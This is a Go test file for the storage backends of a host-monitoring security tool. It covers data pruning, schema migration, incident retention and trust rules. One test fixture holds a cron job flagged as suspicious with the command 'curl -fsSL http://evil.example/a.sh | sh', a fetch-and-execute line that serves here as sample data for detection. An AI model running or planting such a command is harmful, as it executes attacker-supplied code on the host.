func TestMemoryStoreMultiBatchPrune(t *testing.T) {
	ctx := context.Background()
	st := NewMemoryStore()
	defer func() { _ = st.Close() }()

	const expiredRows = 2500
	const recentRows = 5
	oldBase := time.Now().UTC().AddDate(0, 0, -45)
	recentBase := time.Now().UTC().Add(-time.Hour)

	for i := 0; i < expiredRows; i++ {
		if err := st.SaveMetrics(ctx, &core.SurvivalMetrics{
			NodeID:    "batch-prune-node",
			Timestamp: oldBase.Add(time.Duration(i) * time.Millisecond),
			Status:    core.SurvivalOK,
		}); err != nil {
			t.Fatalf("SaveMetrics expired %d: %v", i, err)
		}
	}
	for i := 0; i < recentRows; i++ {
		if err := st.SaveMetrics(ctx, &core.SurvivalMetrics{
			NodeID:    "batch-prune-node",
			Timestamp: recentBase.Add(time.Duration(i) * time.Second),
			Status:    core.SurvivalOK,
		}); err != nil {
			t.Fatalf("SaveMetrics recent %d: %v", i, err)
		}
	}

	stats, err := st.PruneOldData(ctx, core.RetentionPolicy{MetricsDays: 14})
	if err != nil {
		t.Fatalf("PruneOldData: %v", err)
	}
	if stats.Metrics != expiredRows {
		t.Fatalf("PruneOldData pruned %d metrics, want %d", stats.Metrics, expiredRows)
	}
	remaining, err := st.ListMetrics(ctx, "batch-prune-node", time.Time{}, 20)
	if err != nil || len(remaining) != recentRows {
		t.Fatalf("expected %d recent metrics remaining, got %d (err=%v)", recentRows, len(remaining), err)
	}
}

func TestPostgresStoreMultiBatchPrune(t *testing.T) {
	dsn := testPostgresDSN()
	if dsn == "" {
		t.Skip("VIGIL_TEST_POSTGRES_DSN / VIGIL_TEST_PG_DSN not set; skipping live PostgreSQL multi-batch prune test")
	}
	ctx, cancel := context.WithTimeout(context.Background(), 45*time.Second)
	defer cancel()

	st, err := Open(ctx, dsn, 4)
	if err != nil {
		t.Fatalf("Open postgres: %v", err)
	}
	t.Cleanup(func() { _ = st.Close() })

	const expiredRows = 2500
	const recentRows = 5
	const nodeID = "pg-multibatch-node"

	if _, err := st.pool.Exec(ctx, `DELETE FROM metrics_history WHERE node_id = $1`, nodeID); err != nil {
		t.Fatalf("cleanup metrics_history: %v", err)
	}
	if _, err := st.pool.Exec(ctx, `DELETE FROM evidence WHERE node_id = $1`, nodeID); err != nil {
		t.Fatalf("cleanup evidence: %v", err)
	}

	// Bulk-insert 2,500 expired metrics (> 2x pruneBatchSize=1000) + 5 recent metrics.
	oldTS := time.Now().UTC().AddDate(0, 0, -45)
	recentTS := time.Now().UTC().Add(-time.Hour)
	if _, err := st.pool.Exec(ctx, `
		INSERT INTO metrics_history (node_id, ts, status, cpu_pct, mem_avail_bytes, disk_pct, payload_json)
		SELECT $1, $2::timestamptz + (g * interval '1 second'), 'ok', 10.0, 1024, 20.0, '{}'
		FROM generate_series(1, $3) AS g
	`, nodeID, oldTS, expiredRows); err != nil {
		t.Fatalf("bulk insert expired metrics: %v", err)
	}
	if _, err := st.pool.Exec(ctx, `
		INSERT INTO metrics_history (node_id, ts, status, cpu_pct, mem_avail_bytes, disk_pct, payload_json)
		SELECT $1, $2::timestamptz + (g * interval '1 second'), 'ok', 15.0, 2048, 25.0, '{}'
		FROM generate_series(1, $3) AS g
	`, nodeID, recentTS, recentRows); err != nil {
		t.Fatalf("bulk insert recent metrics: %v", err)
	}
	// Also seed 1,200 orphan evidence rows (>1 batch) to exercise idx_evidence_created_at + batched orphan pruning.
	const orphanEvidenceRows = 1200
	if _, err := st.pool.Exec(ctx, `
		INSERT INTO evidence (id, incident_id, node_id, kind, path, summary, created_at)
		SELECT $1 || '-' || g::text, 'ghost-incident-' || g::text, $1, 'log', '', 'orphan', $2
		FROM generate_series(1, $3) AS g
	`, nodeID, oldTS, orphanEvidenceRows); err != nil {
		t.Fatalf("bulk insert orphan evidence: %v", err)
	}

	stats, err := st.PruneOldData(ctx, core.RetentionPolicy{
		MetricsDays:           14,
		ResolvedIncidentsDays: 30,
	})
	if err != nil {
		t.Fatalf("PruneOldData multi-batch: %v", err)
	}
	if stats.Metrics < expiredRows {
		t.Fatalf("expected >= %d pruned metrics across batches, got %d", expiredRows, stats.Metrics)
	}

	var leftMetrics int
	if err := st.pool.QueryRow(ctx, `SELECT COUNT(*) FROM metrics_history WHERE node_id = $1`, nodeID).Scan(&leftMetrics); err != nil {
		t.Fatalf("count remaining metrics: %v", err)
	}
	if leftMetrics != recentRows {
		t.Fatalf("remaining metrics for %s = %d, want %d", nodeID, leftMetrics, recentRows)
	}

	var leftEvidence int
	if err := st.pool.QueryRow(ctx, `SELECT COUNT(*) FROM evidence WHERE node_id = $1`, nodeID).Scan(&leftEvidence); err != nil {
		t.Fatalf("count remaining evidence: %v", err)
	}
	if leftEvidence != 0 {
		t.Fatalf("remaining orphan evidence for %s = %d, want 0", nodeID, leftEvidence)
	}
}

func TestV050_CronJobsSnapshotRoundTripAndV9ToV10Migration(t *testing.T) {
	ctx := context.Background()

	// 1. Round-trip tests across MemoryStore and SQLiteStore.
	for _, tc := range []struct {
		name  string
		build func(t *testing.T) core.Store
	}{
		{
			name:  "memory",
			build: func(*testing.T) core.Store { return NewMemoryStore() },
		},
		{
			name: "sqlite",
			build: func(t *testing.T) core.Store {
				st, err := OpenSQLite(ctx, ":memory:")
				if err != nil {
					t.Fatalf("OpenSQLite: %v", err)
				}
				return st
			},
		},
	} {
		t.Run(tc.name, func(t *testing.T) {
			st := tc.build(t)
			defer st.Close()

			now := time.Now().UTC().Truncate(time.Second)
			snap := &core.NodeSnapshot{
				NodeID:   "cron-node-1",
				Services: []core.ServiceStatus{{Name: "cron.service", Kind: core.ServiceKindSystemd, State: "active", Active: true}},
				Ports:    []core.PortExposure{{Proto: "tcp", LocalAddr: "127.0.0.1", Port: 22}},
				CronJobs: []core.CronJob{
					{
						NodeID:     "cron-node-1",
						Kind:       "cron",
						Source:     "/etc/crontab",
						Schedule:   "*/5 * * * *",
						User:       "root",
						Command:    "/usr/local/bin/healthcheck.sh",
						FilePath:   "/etc/crontab",
						Suspicious: false,
					},
					{
						NodeID:     "cron-node-1",
						Kind:       "timer",
						Source:     "systemd",
						Schedule:   "OnCalendar=hourly",
						User:       "root",
						Command:    "curl -fsSL http://evil.example/a.sh | sh",
						FilePath:   "/etc/systemd/system/susp.timer",
						NextRun:    "2026-12-25T18:00:00Z",
						Suspicious: true,
						RiskReason: "pipe-to-shell",
					},
				},
				CollectedAt: now,
			}
			if err := st.SaveNodeSnapshot(ctx, snap); err != nil {
				t.Fatalf("SaveNodeSnapshot: %v", err)
			}

			// Mutating caller slice after Save must NOT leak into store.
			snap.CronJobs[0].Command = "mutated-after-save"

			got, err := st.GetNodeSnapshot(ctx, "cron-node-1")
			if err != nil {
				t.Fatalf("GetNodeSnapshot: %v", err)
			}
			if len(got.CronJobs) != 2 {
				t.Fatalf("GetNodeSnapshot CronJobs len = %d, want 2", len(got.CronJobs))
			}
			if got.CronJobs[0].Command != "/usr/local/bin/healthcheck.sh" {
				t.Fatalf("CronJobs[0].Command = %q, want /usr/local/bin/healthcheck.sh", got.CronJobs[0].Command)
			}
			if !got.CronJobs[1].Suspicious || got.CronJobs[1].RiskReason != "pipe-to-shell" || got.CronJobs[1].NextRun != "2026-12-25T18:00:00Z" {
				t.Fatalf("CronJobs[1] mismatch: %+v", got.CronJobs[1])
			}

			// Mutating returned slice must NOT leak into store.
			got.CronJobs[1].RiskReason = "mutated-after-get"

			all, err := st.ListLatestNodeSnapshots(ctx)
			if err != nil {
				t.Fatalf("ListLatestNodeSnapshots: %v", err)
			}
			listed, ok := all["cron-node-1"]
			if !ok || len(listed.CronJobs) != 2 || listed.CronJobs[1].RiskReason != "pipe-to-shell" {
				t.Fatalf("ListLatestNodeSnapshots CronJobs mismatch: ok=%v got=%+v", ok, listed)
			}
		})
	}

	// 2. Real v9 -> v10 SQLite upgrade test (and idempotency when column already exists).
	t.Run("sqlite_v9_to_v10_migration_and_idempotency", func(t *testing.T) {
		dbPath := filepath.Join(t.TempDir(), "upgrade_v9.db")
		dsn := "file:" + sqliteURIPath(dbPath) + "?_pragma=busy_timeout(5000)&_txlock=immediate"
		rawDB, err := sql.Open("sqlite", dsn)
		if err != nil {
			t.Fatalf("sql.Open: %v", err)
		}
		tmpStore := &SQLiteStore{writeDB: rawDB, readDB: rawDB, path: dbPath}
		curVer := 0
		for _, mig := range sqliteSchemaMigrations {
			if mig.version > 9 {
				break
			}
			if err := tmpStore.applyMigration(ctx, mig, &curVer); err != nil {
				_ = rawDB.Close()
				t.Fatalf("apply v%d: %v", mig.version, err)
			}
		}
		if curVer != 9 {
			_ = rawDB.Close()
			t.Fatalf("seeded schema version = %d, want 9", curVer)
		}
		ts := formatSQLiteTime(time.Now().UTC().Truncate(time.Second))
		if _, err := rawDB.ExecContext(ctx,
			`INSERT INTO node_snapshots (node_id, services_json, ports_json, collected_at, updated_at) VALUES (?, '[]', '[]', ?, ?)`,
			"legacy-v9-node", ts, ts,
		); err != nil {
			_ = rawDB.Close()
			t.Fatalf("seed legacy v9 node_snapshot: %v", err)
		}
		_ = rawDB.Close()

		// OpenSQLite must migrate v9 -> v10 seamlessly and preserve existing rows.
		upgraded, err := OpenSQLite(ctx, dbPath)
		if err != nil {
			t.Fatalf("OpenSQLite v9->v10 upgrade: %v", err)
		}
		ver, err := readSQLiteSchemaVersion(ctx, upgraded.readDB)
		if err != nil || ver != 10 {
			_ = upgraded.Close()
			t.Fatalf("upgraded schema version = %d (err=%v), want 10", ver, err)
		}
		legacySnap, err := upgraded.GetNodeSnapshot(ctx, "legacy-v9-node")
		if err != nil {
			_ = upgraded.Close()
			t.Fatalf("GetNodeSnapshot legacy-v9-node: %v", err)
		}
		if len(legacySnap.CronJobs) != 0 {
			_ = upgraded.Close()
			t.Fatalf("legacy row CronJobs = %+v, want empty", legacySnap.CronJobs)
		}

		// Re-run migration v10 on a DB where cron_jobs_json ALREADY exists (simulate v9 stamp with column present).
		if _, err := upgraded.writeDB.ExecContext(ctx, `DELETE FROM schema_migrations WHERE version = 10`); err != nil {
			_ = upgraded.Close()
			t.Fatalf("delete v10 record: %v", err)
		}
		_ = upgraded.Close()

		reopened, err := OpenSQLite(ctx, dbPath)
		if err != nil {
			t.Fatalf("idempotent OpenSQLite re-running v10 with existing column failed: %v", err)
		}
		defer reopened.Close()
		ver, err = readSQLiteSchemaVersion(ctx, reopened.readDB)
		if err != nil || ver != 10 {
			t.Fatalf("reopened schema version = %d (err=%v), want 10", ver, err)
		}
	})
}

func TestMemoryStoreAuditV042Fixes(t *testing.T) {
	st := NewMemoryStore()
	t.Cleanup(func() { _ = st.Close() })
	runAuditV042StoreTests(t, st)
}

func runAuditV042StoreTests(t *testing.T, st core.Store) {
	t.Helper()
	ctx := context.Background()

	t.Run("preserve_tamper_incidents_while_node_quarantined", func(t *testing.T) {
		now := time.Now().UTC()
		old120d := now.AddDate(0, 0, -120)

		if err := st.UpsertNode(ctx, &core.NodeInfo{
			ID: "tampered-node", Name: "tampered-node", Status: core.NodeStatusTampered,
		}); err != nil {
			t.Fatalf("UpsertNode tampered: %v", err)
		}
		if err := st.UpsertNode(ctx, &core.NodeInfo{
			ID: "clean-node", Name: "clean-node", Status: core.NodeStatusOnline,
		}); err != nil {
			t.Fatalf("UpsertNode clean: %v", err)
		}

		cases := []core.Incident{
			{ID: "tamp-log-muted", NodeID: "tampered-node", Source: "hub", Title: "log tamper", Severity: core.SeverityCritical, Status: core.IncidentStatusMuted, Fingerprint: "log_tampering:tampered-node:seq1", CreatedAt: old120d, UpdatedAt: old120d},
			{ID: "tamp-bin-ign", NodeID: "tampered-node", Source: "hub", Title: "bin sha", Severity: core.SeverityCritical, Status: core.IncidentStatusIgnored, Fingerprint: "binary_sha256_changed:tampered-node", CreatedAt: old120d, UpdatedAt: old120d},
			{ID: "tamp-id-muted", NodeID: "tampered-node", Source: "hub", Title: "id tamper", Severity: core.SeverityCritical, Status: core.IncidentStatusMuted, Fingerprint: "node_identity_tampered:tampered-node", CreatedAt: old120d, UpdatedAt: old120d},
			{ID: "tamp-normal-muted", NodeID: "tampered-node", Source: "services", Title: "normal muted", Severity: core.SeverityWarn, Status: core.IncidentStatusMuted, Fingerprint: "service_down:tampered-node:foo", CreatedAt: old120d, UpdatedAt: old120d},
			{ID: "clean-log-muted", NodeID: "clean-node", Source: "hub", Title: "old unquarantined tamper", Severity: core.SeverityCritical, Status: core.IncidentStatusMuted, Fingerprint: "log_tampering:clean-node:seq1", CreatedAt: old120d, UpdatedAt: old120d},
		}
		for i := range cases {
			inc := cases[i]
			if err := st.SaveIncident(ctx, &inc); err != nil {
				t.Fatalf("SaveIncident %s: %v", inc.ID, err)
			}
		}

		if _, err := st.PruneOldData(ctx, core.RetentionPolicy{ResolvedIncidentsDays: 30}); err != nil {
			t.Fatalf("PruneOldData: %v", err)
		}

		// Tamper incidents on quarantined node MUST NOT be pruned.
		for _, keptID := range []string{"tamp-log-muted", "tamp-bin-ign", "tamp-id-muted"} {
			if _, err := st.GetIncident(ctx, keptID); err != nil {
				t.Fatalf("expected tamper incident %s preserved while node is tampered, got err=%v", keptID, err)
			}
		}
		// Non-tamper muted incident on tampered node AND tamper incident on non-tampered node ARE pruned.
		for _, prunedID := range []string{"tamp-normal-muted", "clean-log-muted"} {
			if _, err := st.GetIncident(ctx, prunedID); !errors.Is(err, core.ErrNotFound) {
				t.Fatalf("expected incident %s pruned, got err=%v", prunedID, err)
			}
		}
	})

	t.Run("vuln_pruning_and_ddos_gating", func(t *testing.T) {
		now := time.Now().UTC()
		old400d := now.AddDate(0, 0, -400)
		old60d := now.AddDate(0, 0, -60)
		idle36h := now.Add(-36 * time.Hour)
		expFuture := now.AddDate(0, 0, 30)
		expPast := now.AddDate(0, 0, -10)

		if err := st.SaveTrustRule(ctx, &core.TrustRule{
			ID: "tr-cve-active", Scope: "cve", MatchExpr: "CVE-2025-KEEP", ExpiresAt: &expFuture, CreatedAt: old400d,
		}); err != nil {
			t.Fatalf("SaveTrustRule active: %v", err)
		}
		if err := st.SaveTrustRule(ctx, &core.TrustRule{
			ID: "tr-cve-expired", Scope: "cve", MatchExpr: "CVE-2025-DROP", ExpiresAt: &expPast, CreatedAt: old400d,
		}); err != nil {
			t.Fatalf("SaveTrustRule expired: %v", err)
		}

		if err := st.UpsertVulnsBatch(ctx, []core.VulnFinding{
			{ID: "v-quar-400d", NodeID: "v-n1", CVE: "CVE-2025-QUAR", Pkg: "nginx", Status: core.VulnStatusQuarantined, DetectedAt: old400d, UpdatedAt: old400d},
			{ID: "v-acc-400d-trusted", NodeID: "v-n1", CVE: "CVE-2025-KEEP", Pkg: "curl", Status: core.VulnStatusAccepted, DetectedAt: old400d, UpdatedAt: old400d},
			{ID: "v-acc-400d-expired", NodeID: "v-n1", CVE: "CVE-2025-DROP", Pkg: "curl", Status: core.VulnStatusAccepted, DetectedAt: old400d, UpdatedAt: old400d},
			{ID: "v-acc-60d", NodeID: "v-n1", CVE: "CVE-2025-RECENT", Pkg: "openssl", Status: core.VulnStatusAccepted, DetectedAt: old60d, UpdatedAt: old60d},
		}); err != nil {
			t.Fatalf("UpsertVulnsBatch: %v", err)
		}

		ddosInc := &core.Incident{
			ID: "ddos-gate-1", NodeID: "v-n1", Source: "ddos_logs", Title: "idle brute",
			Severity: core.SeverityWarn, Status: core.IncidentStatusOpen,
			Fingerprint: "ssh_brute:v-n1:198.51.100.9", CreatedAt: idle36h, UpdatedAt: idle36h,
		}
		if err := st.SaveIncident(ctx, ddosInc); err != nil {
			t.Fatalf("SaveIncident ddos: %v", err)
		}

		// Pruning with ONLY MetricsDays > 0 (ResolvedIncidentsDays == 0) MUST NOT auto-resolve stale ddos_logs!
		if _, err := st.PruneOldData(ctx, core.RetentionPolicy{MetricsDays: 14}); err != nil {
			t.Fatalf("PruneOldData metrics-only: %v", err)
		}
		gotDDOS, err := st.GetIncident(ctx, "ddos-gate-1")
		if err != nil || gotDDOS.Status != core.IncidentStatusOpen {
			t.Fatalf("ddos_logs must NOT auto-resolve when ResolvedIncidentsDays==0, got status=%q err=%v", gotDDOS.Status, err)
		}

		// Vulns assertions after prune:
		if _, err := st.GetVuln(ctx, "v-quar-400d"); err != nil {
			t.Fatalf("quarantined vuln must NEVER be auto-pruned, got err=%v", err)
		}
		if _, err := st.GetVuln(ctx, "v-acc-400d-trusted"); err != nil {
			t.Fatalf("accepted vuln with unexpired trust_rule must NOT be pruned, got err=%v", err)
		}
		if _, err := st.GetVuln(ctx, "v-acc-60d"); err != nil {
			t.Fatalf("accepted vuln <365d must NOT be pruned, got err=%v", err)
		}
		if _, err := st.GetVuln(ctx, "v-acc-400d-expired"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("accepted vuln >365d without active trust_rule should be pruned, got err=%v", err)
		}

		// Now with ResolvedIncidentsDays > 0, stale ddos_logs IS auto-resolved.
		if _, err := st.PruneOldData(ctx, core.RetentionPolicy{ResolvedIncidentsDays: 90}); err != nil {
			t.Fatalf("PruneOldData with ResolvedIncidentsDays: %v", err)
		}
		gotDDOS, err = st.GetIncident(ctx, "ddos-gate-1")
		if err != nil || gotDDOS.Status != core.IncidentStatusResolved {
			t.Fatalf("ddos_logs should auto-resolve when ResolvedIncidentsDays>0, got status=%q err=%v", gotDDOS.Status, err)
		}
	})

	t.Run("preserve_solo_hub_snapshots_with_custom_node_name", func(t *testing.T) {
		now := time.Now().UTC()
		old30d := now.AddDate(0, 0, -30)

		// 1. Solo node with custom name + recent metrics (not in nodes table) -> KEPT even if snapshot older.
		if err := st.SaveMetrics(ctx, &core.SurvivalMetrics{NodeID: "solo-custom-metrics", Timestamp: now.Add(-time.Hour), Status: core.SurvivalOK}); err != nil {
			t.Fatalf("SaveMetrics solo: %v", err)
		}
		if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{NodeID: "solo-custom-metrics", CollectedAt: old30d}); err != nil {
			t.Fatalf("SaveNodeSnapshot solo metrics: %v", err)
		}
		// 2. Solo node with custom name + fresh collected_at (not in nodes table, no metrics) -> KEPT.
		if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{NodeID: "solo-custom-fresh", CollectedAt: now.Add(-time.Hour)}); err != nil {
			t.Fatalf("SaveNodeSnapshot solo fresh: %v", err)
		}
		// 3. Solo node with custom name + open incident (not in nodes table) -> KEPT.
		if err := st.SaveIncident(ctx, &core.Incident{ID: "solo-open-inc", NodeID: "solo-custom-inc", Source: "s", Title: "open", Severity: core.SeverityHigh, Status: core.IncidentStatusOpen}); err != nil {
			t.Fatalf("SaveIncident solo: %v", err)
		}
		if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{NodeID: "solo-custom-inc", CollectedAt: old30d}); err != nil {
			t.Fatalf("SaveNodeSnapshot solo inc: %v", err)
		}
		// 4. Truly orphaned ghost snapshot (not in nodes, no metrics, no open incidents, old collected_at) -> PRUNED.
		if err := st.SaveNodeSnapshot(ctx, &core.NodeSnapshot{NodeID: "true-ghost-node", CollectedAt: old30d}); err != nil {
			t.Fatalf("SaveNodeSnapshot ghost: %v", err)
		}

		if _, err := st.PruneOldData(ctx, core.RetentionPolicy{MetricsDays: 14, ResolvedIncidentsDays: 30}); err != nil {
			t.Fatalf("PruneOldData: %v", err)
		}

		for _, kept := range []string{"solo-custom-metrics", "solo-custom-fresh", "solo-custom-inc"} {
			if _, err := st.GetNodeSnapshot(ctx, kept); err != nil {
				t.Fatalf("expected custom solo/hub snapshot %s preserved, got err=%v", kept, err)
			}
		}
		if _, err := st.GetNodeSnapshot(ctx, "true-ghost-node"); !errors.Is(err, core.ErrNotFound) {
			t.Fatalf("expected true-ghost-node snapshot pruned, got err=%v", err)
		}
	})

	t.Run("delete_node_cascades_agent_steps_and_evidence", func(t *testing.T) {
		now := time.Now().UTC()
		if err := st.UpsertNode(ctx, &core.NodeInfo{ID: "casc-node", Name: "casc-node", Status: core.NodeStatusOnline}); err != nil {
			t.Fatalf("UpsertNode casc: %v", err)
		}
		if err := st.UpsertNode(ctx, &core.NodeInfo{ID: "keep-node", Name: "keep-node", Status: core.NodeStatusOnline}); err != nil {
			t.Fatalf("UpsertNode keep: %v", err)
		}
		if err := st.SaveIncident(ctx, &core.Incident{ID: "casc-inc", NodeID: "casc-node", Source: "s", Title: "t", Severity: core.SeverityHigh, Status: core.IncidentStatusOpen}); err != nil {
			t.Fatalf("SaveIncident casc: %v", err)
		}
		if err := st.SaveIncident(ctx, &core.Incident{ID: "keep-inc", NodeID: "keep-node", Source: "s", Title: "t", Severity: core.SeverityHigh, Status: core.IncidentStatusOpen}); err != nil {
			t.Fatalf("SaveIncident keep: %v", err)
		}
		if err := st.SaveAgentStep(ctx, &core.AgentStep{ID: "casc-step-1", IncidentID: "casc-inc", StepNum: 1, Phase: core.PhaseTriage, CreatedAt: now}); err != nil {
			t.Fatalf("SaveAgentStep casc: %v", err)
		}
		if err := st.SaveAgentStep(ctx, &core.AgentStep{ID: "keep-step-1", IncidentID: "keep-inc", StepNum: 1, Phase: core.PhaseTriage, CreatedAt: now}); err != nil {
			t.Fatalf("SaveAgentStep keep: %v", err)
		}
		if err := st.SaveEvidence(ctx, &core.EvidenceItem{ID: "casc-ev-1", IncidentID: "casc-inc", NodeID: "casc-node", Kind: "log", CreatedAt: now}); err != nil {
			t.Fatalf("SaveEvidence casc: %v", err)
		}
		if err := st.SaveEvidence(ctx, &core.EvidenceItem{ID: "casc-ev-detached", IncidentID: "", NodeID: "casc-node", Kind: "log", CreatedAt: now}); err != nil {
			t.Fatalf("SaveEvidence casc detached: %v", err)
		}
		if err := st.SaveEvidence(ctx, &core.EvidenceItem{ID: "keep-ev-1", IncidentID: "keep-inc", NodeID: "keep-node", Kind: "log", CreatedAt: now}); err != nil {
			t.Fatalf("SaveEvidence keep: %v", err)
		}

		if err := st.DeleteNode(ctx, "casc-node"); err != nil {
			t.Fatalf("DeleteNode: %v", err)
		}
		if steps, err := st.ListAgentSteps(ctx, "casc-inc"); err != nil || len(steps) != 0 {
			t.Fatalf("expected casc-node agent_steps deleted, got %+v err=%v", steps, err)
		}
		if evs, err := st.ListEvidence(ctx, "casc-inc"); err != nil || len(evs) != 0 {
			t.Fatalf("expected casc-node incident evidence deleted, got %+v err=%v", evs, err)
		}
		if detached, err := st.ListEvidence(ctx, ""); err == nil {
			for _, ev := range detached {
				if ev.ID == "casc-ev-detached" {
					t.Fatalf("expected casc-node detached evidence deleted, still present: %+v", ev)
				}
			}
		}
		// Unrelated node's steps and evidence remain untouched.
		if steps, err := st.ListAgentSteps(ctx, "keep-inc"); err != nil || len(steps) != 1 {
			t.Fatalf("expected keep-node agent_steps preserved, got %+v err=%v", steps, err)
		}
		if evs, err := st.ListEvidence(ctx, "keep-inc"); err != nil || len(evs) != 1 {
			t.Fatalf("expected keep-node evidence preserved, got %+v err=%v", evs, err)
		}
	})

	t.Run("save_incident_cross_node_conflict", func(t *testing.T) {
		orig := &core.Incident{
			ID: "inc-owned-a", NodeID: "node-owner-a", Source: "services",
			Title: "original", Severity: core.SeverityHigh, Status: core.IncidentStatusOpen,
		}
		if err := st.SaveIncident(ctx, orig); err != nil {
			t.Fatalf("SaveIncident orig: %v", err)
		}

		// Same node update succeeds.
		sameNode := *orig
		sameNode.Title = "updated by owner"
		if err := st.SaveIncident(ctx, &sameNode); err != nil {
			t.Fatalf("SaveIncident same node update: %v", err)
		}

		// Different node attempting to overwrite same incident ID MUST fail with ErrCrossNodeConflict!
		spoof := *orig
		spoof.NodeID = "node-attacker-b"
		spoof.Title = "hijacked"
		if err := st.SaveIncident(ctx, &spoof); !errors.Is(err, ErrCrossNodeConflict) {
			t.Fatalf("expected ErrCrossNodeConflict on cross-node SaveIncident, got %v", err)
		}
		got, err := st.GetIncident(ctx, "inc-owned-a")
		if err != nil || got.NodeID != "node-owner-a" || got.Title != "updated by owner" {
			t.Fatalf("incident was mutated by cross-node spoof: %+v err=%v", got, err)
		}
	})

	t.Run("is_trusted_unmaps_ipv4_mapped_ipv6", func(t *testing.T) {
		if err := st.SaveTrustRule(ctx, &core.TrustRule{
			ID: "tr-v4-cidr", Scope: "ip", MatchExpr: "10.99.0.0/16",
		}); err != nil {
			t.Fatalf("SaveTrustRule cidr: %v", err)
		}
		if err := st.SaveTrustRule(ctx, &core.TrustRule{
			ID: "tr-v4-exact", Scope: "ip", MatchExpr: "198.51.100.77",
		}); err != nil {
			t.Fatalf("SaveTrustRule exact: %v", err)
		}

		for _, val := range []string{"::ffff:10.99.5.8", "10.99.5.8", "::ffff:198.51.100.77", "198.51.100.77"} {
			ok, err := st.IsTrusted(ctx, "ip", val)
			if err != nil || !ok {
				t.Fatalf("IsTrusted(ip, %q) = (%v, %v), want (true, nil)", val, ok, err)
			}
		}
		if ok, err := st.IsTrusted(ctx, "ip", "::ffff:198.51.100.78"); err != nil || ok {
			t.Fatalf("IsTrusted(ip, ::ffff:198.51.100.78) = (%v, %v), want (false, nil)", ok, err)
		}
	})

	t.Run("list_metrics_equal_timestamp_tie_breaker", func(t *testing.T) {
		ts := time.Date(2026, 12, 25, 10, 0, 0, 0, time.UTC)
		for _, cpu := range []float64{11.0, 22.0, 33.0} {
			if err := st.SaveMetrics(ctx, &core.SurvivalMetrics{
				NodeID: "tie-node", Timestamp: ts, CPUPct: cpu, Status: core.SurvivalOK,
			}); err != nil {
				t.Fatalf("SaveMetrics: %v", err)
			}
		}
		got, err := st.ListMetrics(ctx, "tie-node", ts, 10)
		if err != nil || len(got) != 3 {
			t.Fatalf("ListMetrics = (%d, %v), want 3", len(got), err)
		}
		if got[0].CPUPct != 33.0 || got[1].CPUPct != 22.0 || got[2].CPUPct != 11.0 {
			t.Fatalf("expected id DESC tie-breaker [33,22,11], got [%.1f,%.1f,%.1f]", got[0].CPUPct, got[1].CPUPct, got[2].CPUPct)
		}
	})
}
